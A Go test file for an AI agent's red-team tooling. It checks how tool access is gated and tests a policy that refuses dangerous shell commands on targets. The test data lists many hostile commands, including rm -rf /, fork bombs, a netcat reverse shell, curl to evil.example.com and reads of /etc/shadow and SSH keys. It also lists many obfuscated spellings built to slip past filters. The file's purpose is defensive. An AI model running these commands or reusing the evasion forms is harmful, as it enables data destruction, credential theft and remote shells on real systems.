package agent

import (
	"context"
	"strings"
	"testing"

	"github.com/Autumn-27/artex/traffic"
	actool "github.com/Autumn-27/norma/tool"
)

// fakeRedteamRuntime is the live switch the tools read on every call.
type fakeRedteamRuntime struct {
	on    bool
	rec   WireRecorder
	proxy string
}

func (f fakeRedteamRuntime) Enabled() bool { return f.on }

func (f fakeRedteamRuntime) Recorder() WireRecorder {
	if !f.on {
		return nil
	}
	return f.rec
}

func (f fakeRedteamRuntime) UpstreamProxy() string { return f.proxy }

func redteamContextFor(rt RedteamRuntime) context.Context {
	ctx := context.Background()
	if rt != nil {
		ctx = WithRedteamRuntime(ctx, rt)
	}
	return ctx
}

// With the switch off, no red-team tool is advertised at all — not even a
// disabled stub.
func TestRedteamToolsAbsentWhenSwitchOff(t *testing.T) {
	tsx := NewToolSet(nil, "worker")
	base := []actool.CoreTool{}
	for _, name := range []string{"", "disabled"} {
		ctx := redteamContextFor(nil)
		rt := fakeRedteamRuntime{on: false, rec: &fakeWireRecorder{}}
		if name == "disabled" {
			ctx = redteamContextFor(rt)
		}
		for _, worker := range []bool{true, false} {
			got := toolNameSet(withRedteamTools(ctx, tsx, base, worker))
			for _, tool := range redteamToolNames {
				if got[tool] {
					t.Fatalf("%s/worker=%v: %s must not exist", name, worker, tool)
				}
			}
		}
	}
	// A switch that is on with no evidence recorder is still off: nothing could
	// be recorded, so nothing may be sent.
	noRecorder := redteamContextFor(fakeRedteamRuntime{on: true})
	if got := toolNameSet(withRedteamTools(noRecorder, tsx, base, true)); len(got) != 0 {
		t.Fatalf("no recorder: tools exposed: %v", got)
	}
}

// A worker gets the execution tools, a planner only the perception tools.
func TestRedteamToolSplitBetweenWorkerAndPlanner(t *testing.T) {
	tsx := NewToolSet(nil, "worker")
	ctx := redteamContextFor(fakeRedteamRuntime{on: true, rec: &fakeWireRecorder{}})
	worker := toolNameSet(withRedteamTools(ctx, tsx, nil, true))
	for _, tool := range redteamExecToolNames {
		if !worker[tool] {
			t.Fatalf("worker is missing %s", tool)
		}
	}
	// The worker reads its own sessions; waf_profile with action=list covers the
	// profiles, so a worker does not need the planner-only waf_profile_list.
	if !worker[toolGetShellList] {
		t.Fatalf("worker is missing %s: %v", toolGetShellList, worker)
	}
	planner := toolNameSet(withRedteamTools(ctx, tsx, nil, false))
	for _, tool := range redteamExecToolNames {
		if planner[tool] {
			t.Fatalf("planner must not hold %s", tool)
		}
	}
	if !planner[toolWAFProfileList] || !planner[toolGetShellList] {
		t.Fatalf("planner perception tools missing: %v", planner)
	}
}

// The gate is fail-closed and names the reason, so the model does not fall back
// to Bash or curl.
func TestRedteamGateFailsClosed(t *testing.T) {
	if _, err := redteamGate(context.Background(), toolGetShellExec); err == nil ||
		!strings.Contains(err.Error(), "not configured") {
		t.Fatalf("no runtime: %v", err)
	}
	ctx := redteamContextFor(fakeRedteamRuntime{on: false})
	if _, err := redteamGate(ctx, toolWAFBypass); err == nil ||
		!strings.Contains(err.Error(), "switch is off") ||
		!strings.Contains(err.Error(), "Bash") {
		t.Fatalf("switch off: %v", err)
	}
	ctx = redteamContextFor(fakeRedteamRuntime{on: true})
	if _, err := redteamGate(ctx, toolWAFBypass); err == nil ||
		!strings.Contains(err.Error(), "evidence storage is unavailable") {
		t.Fatalf("no recorder: %v", err)
	}
	rec := &fakeWireRecorder{}
	ctx = redteamContextFor(fakeRedteamRuntime{on: true, rec: rec})
	got, err := redteamGate(ctx, toolWAFBypass)
	if err != nil || got != rec {
		t.Fatalf("enabled gate: %v %v", got, err)
	}
}

// The prompt text is code-owned and only present while the switch is on.
func TestRedteamPromptBlocks(t *testing.T) {
	if got := workerRedteamBlock(false); got != "" {
		t.Fatalf("worker block must be empty when off, got %q", got)
	}
	if got := plannerRedteamBlock(false); got != "" {
		t.Fatalf("planner block must be empty when off, got %q", got)
	}
	worker := workerRedteamBlock(true)
	for _, want := range []string{toolWAFProfile, toolWAFBypass, toolGetShellOpen, toolGetShellClose, "清理", "marker"} {
		if !strings.Contains(worker, want) {
			t.Fatalf("worker block is missing %q", want)
		}
	}
	if !strings.Contains(worker, "响应不同 ≠ 绕过") {
		t.Fatal("worker block must say that a different response is not a bypass")
	}
	planner := plannerRedteamBlock(true)
	for _, want := range []string{toolWAFBypass, toolGetShellOpen, "footholds"} {
		if !strings.Contains(planner, want) {
			t.Fatalf("planner block is missing %q", want)
		}
	}
	for _, tool := range redteamExecToolNames {
		if strings.Contains(workerRedteamBlock(false), tool) {
			t.Fatalf("the off block names %s", tool)
		}
	}
}

// The command policy decides on the form a shell would execute, not on a literal
// substring: every equivalent spelling of the same command is refused, including
// the ones that hid it behind a wrapper, a substitution, an interpreter, a glob, a
// brace or a numeric spelling.
func TestRedteamCommandPolicy(t *testing.T) {
	for _, tc := range []struct {
		command  string
		category string
	}{
		// Literal forms.
		{"rm -rf /", "destructive"},
		{"dd if=/dev/zero of=/dev/sda", "destructive"},
		{"crontab -l", "persistence"},
		{"echo x >> ~/.ssh/authorized_keys", "persistence"},
		{"curl http://evil.example.com/x", "outbound"},
		{"wget http://evil.example.com/x", "outbound"},
		{"nc -e /bin/sh 1.2.3.4 4444", "outbound"},
		{"find / -name id_rsa", "mass_collection"},
		{"cat /etc/shadow", "mass_collection"},
		{"cat ~/.ssh/id_rsa", "mass_collection"},
		{":(){ :|:& };:", "destructive"},
		{": () { :|:& };:", "destructive"},
		{"while :; do :; done", "destructive"},
		{"while true; do :; done", "destructive"},
		{"for ((;;)); do :; done", "destructive"},
		// Escape, $IFS and split-flag spellings.
		{`r\m -rf /`, "destructive"},
		{"rm${IFS}-rf${IFS}/", "destructive"},
		{"rm$IFS-rf$IFS/", "destructive"},
		{"rm -r -f /", "destructive"},
		{`rm -rf "/"`, "destructive"},
		{`cron\t\ab -l`, "persistence"},
		// Wrapper programs with their own options.
		{"sudo -i", "privilege_escalation"},
		{"su -", "privilege_escalation"},
		{"doas id", "privilege_escalation"},
		{"env -i rm -rf /", "destructive"},
		{"timeout 5 rm -rf /", "destructive"},
		{"nice -n 10 rm -rf /", "destructive"},
		{"nohup -- rm -rf /", "destructive"},
		{"exec -a x rm -rf /", "destructive"},
		{"command -p rm -rf /", "destructive"},
		{"stdbuf -oL sh -c 'rm -rf /'", "destructive"},
		{"xargs -0 rm -rf /", "destructive"},
		{"env -i curl http://evil.example.com/x", "outbound"},
		{"nice -n 10 curl http://evil.example.com/x", "outbound"},
		{"busybox wget http://evil.example.com/x", "outbound"},
		{"busybox sh -c 'rm -rf /'", "destructive"},
		// Command substitution, grouping, ANSI-C and empty substitutions.
		{"echo $(rm -rf /)", "destructive"},
		{"$(rm -rf /)", "destructive"},
		{"echo `rm -rf /`", "destructive"},
		{"$({rm,-rf,/})", "destructive"},
		{"{rm,-rf,/}", "destructive"},
		{`$'\x72\x6d' -rf /`, "destructive"},
		{"r$()m -rf /", "destructive"},
		{"r``m -rf /", "destructive"},
		{"r$''m -rf /", "destructive"},
		{"r$'\\0'm -rf /", "destructive"},
		{"r$'\\x00'm -rf /", "destructive"},
		{"bash -c 'r$()m -rf /'", "destructive"},
		// Interpreters carrying the payload in a string.
		{`python3 -c '__import__("os").system("rm -rf /")'`, "destructive"},
		{`python3 -c 'import os;os.system("rm -rf /")'`, "destructive"},
		{`perl -e 'system("rm -rf /")'`, "destructive"},
		{`php -r 'system("curl http://evil.example.com/x")'`, "outbound"},
		{"python3.11 -m http.server", "outbound"},
		{"sh -c -- 'rm -rf /'", "destructive"},
		{"bash -i", "outbound"},
		{"sh -i", "outbound"},
		{"busybox sh -i", "outbound"},
		// Encoded payload piped into a shell, in every decoder form.
		{"echo cm0gLXJmIC8=|base64 -d|sh", "destructive"},
		{"openssl base64 -d -in /tmp/x | sh", "destructive"},
		{"openssl aes-256-cbc -d -in /tmp/x | sh", "destructive"},
		{"xxd -r payload | sh", "destructive"},
		{"openssl enc -d -base64 -in payload | bash", "destructive"},
		{"openssl s_client -connect 1.2.3.4:443", "outbound"},
		// Equivalent spellings of the root path, including root-level globs.
		{"rm -rf /./", "destructive"},
		{"rm -rf //", "destructive"},
		{"rm -rf /../", "destructive"},
		{"rm -rf /tmp/..", "destructive"},
		{"rm -rf /*", "destructive"},
		{"rm -rf /e*", "destructive"},
		{"rm -rf /etc*", "destructive"},
		{"rm -rf /?*", "destructive"},
		{"rm -rf /../*", "destructive"},
		{"rm -rf /et[c]", "destructive"},
		{"rm -rf /e{t,}c", "destructive"},
		{"find /* -delete", "destructive"},
		{"find /et[c] -delete", "destructive"},
		{"find // -delete", "destructive"},
		{"tar -c -f /tmp/x /*", "mass_collection"},
		{"tar -c -f /tmp/x /et[c]", "mass_collection"},
		{"tar --create -f /tmp/x /", "mass_collection"},
		{"zip -r /tmp/x /*", "mass_collection"},
		{"zip -r /tmp/x /./", "mass_collection"},
		{"zip -r /tmp/x /etc", "mass_collection"},
		// A deeper glob inside a protected root stays refused.
		{"rm -rf /var/www/*.php", "destructive"},
		// Destructive and recursive deletion targets.
		{"rm -rf /etc", "destructive"},
		{"rm -rf /usr", "destructive"},
		{"rm -rf ~", "destructive"},
		{"rm -r /etc", "destructive"},
		{"rm /etc/passwd", "destructive"},
		{"rm -f /etc/passwd", "destructive"},
		{"rm -rf /home", "destructive"},
		{"rm -rf /home/*", "destructive"},
		{"rm -rf ../../*", "destructive"},
		{"rm -rf *", "destructive"},
		// Numeric modes: leading zeros, attached values and long forms.
		{"chmod u+s /bin/sh", "privilege_escalation"},
		{"chmod 4755 /bin/sh", "privilege_escalation"},
		{"chmod 04755 /bin/sh", "privilege_escalation"},
		{"chmod 004755 /bin/sh", "privilege_escalation"},
		{"chmod 7755 /bin/sh", "privilege_escalation"},
		{"chmod 5755 /bin/sh", "privilege_escalation"},
		{"chmod 3755 /bin/sh", "privilege_escalation"},
		{"chmod 7777 /bin/sh", "privilege_escalation"},
		{"chmod u=rwxs /bin/sh", "privilege_escalation"},
		{"chmod --reference=/bin/su /tmp/x", "privilege_escalation"},
		{"install -m 4755 /bin/sh /tmp/x", "privilege_escalation"},
		{"install -m4755 /bin/sh /tmp/x", "privilege_escalation"},
		{"install -m 04755 /bin/sh /tmp/x", "privilege_escalation"},
		{"install --mode=4755 /bin/sh /tmp/x", "privilege_escalation"},
		{"install --mode 4755 /bin/sh /tmp/x", "privilege_escalation"},
		// Ownership, including numeric ids with leading zeros.
		{"chown root /tmp/x", "privilege_escalation"},
		{"chown 0:0 /tmp/x", "privilege_escalation"},
		{"chown :0 file", "privilege_escalation"},
		{"chown 0.0 file", "privilege_escalation"},
		{"chown root.root file", "privilege_escalation"},
		{"chown 00:00 /tmp/x", "privilege_escalation"},
		{"chown 000 /tmp/x", "privilege_escalation"},
		// Zero sizes in every spelling.
		{"truncate -s 0 /etc/passwd", "destructive"},
		{"truncate -s 00 /etc/passwd", "destructive"},
		{"truncate -s 0K /etc/passwd", "destructive"},
		{"truncate -s 0B /etc/passwd", "destructive"},
		{"truncate -s0 /etc/passwd", "destructive"},
		// Writes to critical files.
		{"dd if=/dev/zero of=/etc/passwd", "destructive"},
		{"echo x > /etc/passwd", "destructive"},
		{"echo x >/etc/passwd", "destructive"},
		{"cp /dev/null /etc/passwd", "destructive"},
		{"ln -sf /dev/null /etc/passwd", "destructive"},
		{"sed -i 's/.*//' /etc/passwd", "destructive"},
		// Permission removal on protected paths.
		{"chmod a-rwx /etc/passwd", "destructive"},
		{"chmod ugo-rwx /etc/passwd", "destructive"},
		{"chmod a= /etc/passwd", "destructive"},
		{"chmod 000 /", "destructive"},
		{"chmod -R 000 /etc", "destructive"},
		// Destructive find actions under a protected path.
		{"find /etc -delete", "destructive"},
		{"find /etc -exec rm -rf {} +", "destructive"},
		{"find /etc -exec shred -u {} +", "destructive"},
		// Filesystem creation, reboot and other destructive programs.
		{"mkfs.ext4 /dev/nvme0n1", "destructive"},
		{"mke2fs /dev/nvme0n1", "destructive"},
		{"mkswap /dev/sda", "destructive"},
		{"wipefs -a /dev/sda", "destructive"},
		{"shutdown -h now", "destructive"},
		{"systemctl reboot", "destructive"},
		{"systemctl poweroff", "destructive"},
		{"systemctl halt", "destructive"},
		{"systemctl kexec", "destructive"},
		{"systemctl isolate reboot.target", "destructive"},
		{"systemctl start poweroff.target", "destructive"},
		{"systemctl start kexec.target", "destructive"},
		{"systemctl isolate poweroff.target", "destructive"},
		{"systemctl start reboot.target", "destructive"},
		{"systemctl start halt.target", "destructive"},
		{"systemctl isolate halt.target", "destructive"},
		{"telinit 0", "destructive"},
		{"init 6", "destructive"},
		// Block devices reached through a redirect or a writer program.
		{"cp file /dev/sda", "destructive"},
		{"tee /dev/sda", "destructive"},
		{"cat file > /dev/nvme0n1", "destructive"},
		{">|/dev/sda", "destructive"},
		{"sed -n 1p x > /dev/sda", "destructive"},
		{"dd if=x a b c d e f g h i j k of=/dev/sda", "destructive"},
		{"rm -rf a b c d e f g h i j k /", "destructive"},
		// Path traversal and relative forms of a dangerous program.
		{"/usr/bin/../bin/rm -rf /", "destructive"},
		{"/bin/./rm -rf /", "destructive"},
		{"sub/../rm -rf /", "destructive"},
		{"~/bin/rm -rf /", "destructive"},
		// setcap and service enable.
		{"setcap cap_setuid+ep /tmp/x", "privilege_escalation"},
		{"service nginx enable", "persistence"},
		{"service nginx status && service x enable", "persistence"},
		// P0-1: truncate decides on the zero size and the target, not only on a
		// critical file name.
		{"truncate -s 0 /etc/nginx/nginx.conf", "destructive"},
		{"truncate -s 0 /var/www/html/index.php", "destructive"},
		{"truncate -s 0 ~/.ssh/id_ed25519", "destructive"},
		{"truncate -s 0 /etc/hosts", "destructive"},
		// P0-2: critical files are patterns too.
		{"rm /etc/passw?", "destructive"},
		{"rm -f /etc/passw?", "destructive"},
		{"cp /dev/null /etc/passw?", "destructive"},
		{"dd of=/etc/passw?", "destructive"},
		{"ln -sf /dev/null /etc/passw?", "destructive"},
		{"echo x > /etc/passw?", "destructive"},
		{"cp /dev/null /etc/passw{d,}", "destructive"},
		// P0-4: GNU sed --in-place=SUFFIX.
		{"sed --in-place Running 's/.*//' /etc/passwd", "destructive"},
		{"sed --in-place=.bak 's/.*//' /etc/passwd", "destructive"},
		// P0-5: combined decode short flags.
		{"echo cm0gLXJmIC8= | base64 -di | sh", "destructive"},
		{"echo cm0gLXJmIC8= | base64 -id | sh", "destructive"},
		// P0-6: the program path itself may be a glob or brace pattern.
		{"/bin/r? -rf /", "destructive"},
		{"/bin/r[m] -rf /", "destructive"},
		{"/bin/rm* -rf /", "destructive"},
		{"./r? -rf /", "destructive"},
		{"/bin/{rm,foo} -rf /", "destructive"},
		// P0-7: an inline brace group is a word of its own.
		{"{r,e}m -rf /", "destructive"},
		// P1-8: an unset variable is empty.
		{"r${x}m -rf /", "destructive"},
		{"bash -c 'r${x}m -rf /'", "destructive"},
		{"r${x}${y}m -rf /", "destructive"},
		// P1-9: tar --file=ARCHIVE.
		{"tar --create --file=/tmp/x /", "mass_collection"},
		{"tar --create --file /tmp/x /", "mass_collection"},
		{"tar --create --file=/tmp/x /etc", "mass_collection"},
		{"tar -P -cf /tmp/x /", "mass_collection"},
		{"tar --absolute-names -cf /tmp/x /", "mass_collection"},
		// P1-10: the run level after a timeout.
		{"telinit -t 5 0", "destructive"},
		// The run level after the timeout is still a run level.
		{"telinit -t 6 s", "destructive"},
		{"telinit 0", "destructive"},
		// P1-11: device-mapper entry points.
		{"dd of=/dev/mapper/vg-root", "destructive"},
		{"echo x > /dev/mapper/vg-root", "destructive"},
		{"cp file /dev/mapper/vg-root", "destructive"},
		// P1-12: the other ways to hand a file to root.
		{"chown --reference=/etc/shadow /tmp/x", "privilege_escalation"},
		{"install -o root -g root /tmp/x /tmp/y", "privilege_escalation"},
		{"install --owner=root /tmp/x /tmp/y", "privilege_escalation"},
		// P0-1: block devices are resolved before the prefix check.
		{"dd of=//dev/sda", "destructive"},
		{"cp /dev/null /dev/./sda", "destructive"},
		{"cp /dev/null /dev/../dev/sda", "destructive"},
		{"unlink /etc/passwd", "destructive"},
		// P0-2: shapes are matched after normalisation too.
		{"while $IFS true; do :; done", "destructive"},
		{`cat < $'\x2fdev/tcp/127.0.0.1/4444'`, "outbound"},
		// P0-3: a special parameter is one character.
		{"r$@m -rf /", "destructive"},
		{"r$*m -rf /", "destructive"},
		{"r$1m -rf /", "destructive"},
		// P0-4: brace groups combine with substitutions and with each other.
		{"{$(rm -rf /),x}", "destructive"},
		{"{r,e}{m,x} -rf /", "destructive"},
		// P0-5: a globbed formatter or interpreter.
		{"/sbin/mkfs.ex? /dev/sda", "destructive"},
		{"/usr/bin/pytho? -m http.server", "outbound"},
		// P1-8/P1-10: the run level on either side of -t, and real brace members.
		{"telinit 0 -t 5", "destructive"},
		{"cp /dev/null /etc/passw{d,e}", "destructive"},
		{"cp /dev/null /etc/{passwd,foo}", "destructive"},
		// QA-A: a brace group larger than the expansion cap must not silently drop
		// members (the 9th member here is /etc).
		{"rm -rf /{tmp,a,b,c,d,e,f,g,etc}", "destructive"},
		{"cp /dev/null /{tmp,a,b,c,d,e,f,g,etc/passwd}", "destructive"},
		// A brace member that is itself a glob.
		{"rm -rf /{d,?}", "destructive"},
		{"cp /dev/null /etc/passw{d,?}", "destructive"},
		// QA-B: an expansion too large to decide fails closed instead of falling back
		// to the unexpanded text.
		{strings.Repeat("{r,e}", 11) + "m -rf /", "complex"},
		// QA-6: globbed formatter and interpreter names, including a version.
		{"/sbin/mkfs.ext? /dev/sda", "destructive"},
		{"/usr/bin/python? -m http.server", "outbound"},
		{"/usr/bin/python3.1? -m http.server", "outbound"},
		// QA blocker: a nested brace group is expanded, not truncated at its first }.
		{"{r,{m,x}}m -rf /", "destructive"},
		{"{r,{m,x}}{,x}m -rf /", "destructive"},
		// QA-8: the run level on either side of the timeout.
		{"telinit 0 -t 5", "destructive"},
		{"telinit -t 5 0", "destructive"},
		// m1: `preset-all` is persistence; `status enable` names a service and is not.
		{"systemctl preset-all", "persistence"},
		// Shape checks.
		{"   ", "empty"},
		{strings.Repeat("a", 1100), "too_long"},
	} {
		category, reason := redteamCommandRefusal(tc.command)
		if category != tc.category {
			t.Errorf("%q: category = %q, want %q (%s)", tc.command, category, tc.category, reason)
		}
		if reason == "" {
			t.Errorf("%q: no reason", tc.command)
		}
	}
}

// A false positive costs a retry; a false negative destroys the target. Still, the
// commands a GetShell session actually needs must pass, including the internal
// marker that cmd_http renders on every open and exec.
func TestRedteamCommandPolicyAllowsNormalWork(t *testing.T) {
	for _, command := range []string{
		"id", "whoami", "hostname", "uname -a", "pwd", "ls -la", "ps aux",
		"cat /etc/hostname", "cat /etc/passwd", "ip addr", "df -h", "netstat -an",
		"rm /tmp/x", "rm -rf /tmp/pentest", "rm -r /tmp/pentest", "rm -rf /tmp/pentest/*",
		"chmod 644 /tmp/x", "chmod -R 755 /tmp/app", "chmod 755 /var/www/html",
		"chmod 644 styles.css", "chmod 644 test.php", "chmod u-s /bin/sh",
		"chmod a-s /tmp/x", "chmod 000 /tmp/x", "truncate -s 0 /tmp/x",
		"find /tmp -name id_rsa", "find /var/log -name '*.log'", "find /etc -name passwd",
		"tar -xzf /tmp/a.tar.gz", "tar -czf /tmp/a.tar.gz /tmp/app",
		"sed -n 1,5p /etc/hostname", "sed -i 's/a/b/' /tmp/x",
		"id > /dev/null", "echo done > /dev/null", "dd if=/dev/zero of=/dev/null count=1",
		"systemctl status nginx", "systemctl start nginx", "systemctl reload nginx",
		"systemctl is-enabled nginx", "systemctl list-unit-files | grep enabled",
		"systemctl isolate multi-user.target", "systemctl isolate graphical.target",
		"systemctl isolate rescue.target",
		"service nginx status", "service nginx restart",
		"ls /usr/bin", "stat /bin/sh", "sh -c 'id'", "grep -n root /etc/passwd",
		"printf 'hello\\n'", "uname -r", "ls /var/log",
		"echo x > /var/www/html/x", "openssl base64 -d -in /tmp/x",
		"truncate -s 0 /tmp/x", "truncate -s 100 /etc/hostname",
		"rm /etc/hostname? ", "sed -i 's/a/b/' /tmp/x", "sed -n 1p /etc/passwd",
		"base64 -d /tmp/x", "tar -xzf /tmp/a.tar.gz", "tar -czf /tmp/a.tar.gz /tmp/app",
		"telinit 3", "telinit -t 6 3", "systemctl status enable",
		"service enable status", "cp /dev/null /tmp/x", "cat /etc/passw?",
	} {
		if category, reason := redteamCommandRefusal(command); category != "" {
			t.Errorf("%q was refused as %s: %s", command, category, reason)
		}
	}
	// The internal marker must never be refused: cmd_http checks the rendered value.
	for _, nonce := range []string{"abc123", "0f0f0f0f0f0f0f0f0f0f0f0f0f0f0f0"} {
		marker := MarkerShellCommand(nonce, "reflection-probe")
		if category, reason := redteamCommandRefusal(marker); category != "" {
			t.Fatalf("the internal marker was refused as %s: %s (%q)", category, reason, marker)
		}
	}
	// A marker rendered into a cmd_http template must pass as a whole too.
	rendered := strings.Replace("127.0.0.1; {{CMD}}", "{{CMD}}", MarkerShellCommand("abc", "def"), 1)
	if category, reason := redteamCommandRefusal(rendered); category != "" {
		t.Fatalf("the rendered marker template was refused as %s: %s (%q)", category, reason, rendered)
	}
}

// A false positive costs a retry; a false negative destroys the target. Still, the
// commands a GetShell session actually needs must pass, including the internal
// marker that cmd_http renders on every open and exec.

// The marker oracle needs two rounds with different nonces and never accepts a
// reflected input as execution.
func TestCommandMarkerOracle(t *testing.T) {
	var outNonce, inNonce string
	render := func(out, in string) (string, error) {
		outNonce, inNonce = out, in
		return MarkerShellCommand(out, in), nil
	}
	// Confirmed: each round returns the computed token.
	verdict := runCommandMarker(render, func(_ int, _ string) (traffic.AccessAnswer, string, error) {
		body := "prefix " + MarkerExpectedToken(outNonce) + " suffix"
		return traffic.AccessAnswer{Status: 200, Body: []byte(body), Whole: true}, "e1", nil
	})
	if !verdict.Confirmed || verdict.Verdict != MarkerConfirmed || len(verdict.ExchangeIDs) != 2 {
		t.Fatalf("confirmed verdict = %+v", verdict)
	}
	// Reflected only: the body holds the inputs, never the computed token.
	verdict = runCommandMarker(render, func(_ int, _ string) (traffic.AccessAnswer, string, error) {
		body := "echo " + outNonce + " " + inNonce
		return traffic.AccessAnswer{Status: 200, Body: []byte(body), Whole: true}, "e1", nil
	})
	if verdict.Confirmed || verdict.Verdict != MarkerReflectedOnly {
		t.Fatalf("reflected verdict = %+v", verdict)
	}
	// Nothing came back.
	verdict = runCommandMarker(render, func(_ int, _ string) (traffic.AccessAnswer, string, error) {
		return traffic.AccessAnswer{Status: 200, Body: []byte("nothing"), Whole: true}, "e1", nil
	})
	if verdict.Confirmed || verdict.Verdict != MarkerNoOutput {
		t.Fatalf("no-output verdict = %+v", verdict)
	}
	// A missing answer is not_sent, never a success.
	verdict = runCommandMarker(render, func(_ int, _ string) (traffic.AccessAnswer, string, error) {
		return traffic.AccessAnswer{}, "", context.DeadlineExceeded
	})
	if verdict.Confirmed || verdict.Verdict != MarkerNotSent {
		t.Fatalf("not-sent verdict = %+v", verdict)
	}
}

func TestMarkerTokensAreNotSelfExpressions(t *testing.T) {
	const out = "abcdef0123456789"
	command := MarkerShellCommand(out, "reflection")
	expected := MarkerExpectedToken(out)
	if strings.Contains(command, expected) {
		t.Fatal("the expected token must not appear in the request itself")
	}
	if !strings.Contains(command, out) || !strings.Contains(command, "# reflection") {
		t.Fatalf("command = %q", command)
	}
}
